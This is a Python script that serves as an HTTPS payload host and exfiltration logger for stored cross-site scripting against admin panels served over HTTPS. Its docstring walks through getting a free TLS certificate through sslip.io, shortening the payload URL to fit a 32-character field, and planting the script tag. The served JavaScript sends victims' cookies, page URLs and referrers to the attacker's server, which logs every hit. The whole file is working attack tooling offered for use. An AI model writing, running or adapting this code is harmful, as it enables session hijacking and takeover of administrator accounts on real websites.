#!/usr/bin/env python3
"""HTTPS payload host + same-origin exfil log (for stored-XSS into an HTTPS admin panel).

Why: an admin panel served over HTTPS will not execute a <script src="http://..."> (mixed content)
and will not trust a self-signed cert. This server gives you a real TLS endpoint without owning a domain:

  1) certbot certonly --standalone -d <ip-with-dashes>.sslip.io      # sslip.io resolves <ip>.sslip.io -> <ip>
  2) python3 https_payload_server.py \
       --cert /etc/letsencrypt/live/<host>/fullchain.pem \
       --key  /etc/letsencrypt/live/<host>/privkey.pem --port 443 --log hit.log
  3) short-link it:  curl 'https://is.gd/create.php?format=simple&url=https%3A%2F%2F<host>%2Fjs'
  4) plant:          <script src=//is.gd/XXXXXX>          # 27 chars, fits a 32-char field

The served JS exfils cookie + page URL + referer to /log on the SAME origin (relative fetch),
so there is no mixed-content block. Every request is appended to --log as one JSON line.
"""
import argparse, json, ssl
from datetime import datetime, timezone
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

JS = ("fetch('/log?c='+encodeURIComponent(document.cookie)"
      "+'&u='+encodeURIComponent(location.href)"
      "+'&r='+encodeURIComponent(document.referrer));")


def make_handler(log_path):
    class H(BaseHTTPRequestHandler):
        def _record(self):
            rec = {
                't': datetime.now(timezone.utc).isoformat(),
                'ip': self.client_address[0],
                'path': self.path,
                'ua': self.headers.get('User-Agent'),
                'ref': self.headers.get('Referer'),
                'cookie': self.headers.get('Cookie'),
            }
            with open(log_path, 'a', encoding='utf-8') as f:
                f.write(json.dumps(rec, ensure_ascii=False) + '\n')

        def do_GET(self):
            self._record()
            if self.path.startswith('/log'):
                self.send_response(204)
                self.end_headers()
                return
            body = JS.encode()
            self.send_response(200)
            self.send_header('Content-Type', 'application/javascript')
            self.send_header('Content-Length', str(len(body)))
            self.send_header('Access-Control-Allow-Origin', '*')
            self.send_header('Cache-Control', 'no-store')
            self.end_headers()
            self.wfile.write(body)

        def do_HEAD(self):
            self._record()
            self.send_response(200)
            self.send_header('Content-Type', 'application/javascript')
            self.end_headers()

        def log_message(self, *a):
            pass

    return H


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('--cert', required=True)
    ap.add_argument('--key', required=True)
    ap.add_argument('--port', type=int, default=443)
    ap.add_argument('--log', default='hit.log')
    a = ap.parse_args()
    srv = ThreadingHTTPServer(('0.0.0.0', a.port), make_handler(a.log))
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    ctx.load_cert_chain(a.cert, a.key)
    srv.socket = ctx.wrap_socket(srv.socket, server_side=True)
    print(f'listening https://0.0.0.0:{a.port} log={a.log}', flush=True)
    try:
        srv.serve_forever()
    except KeyboardInterrupt:
        pass


if __name__ == '__main__':
    main()
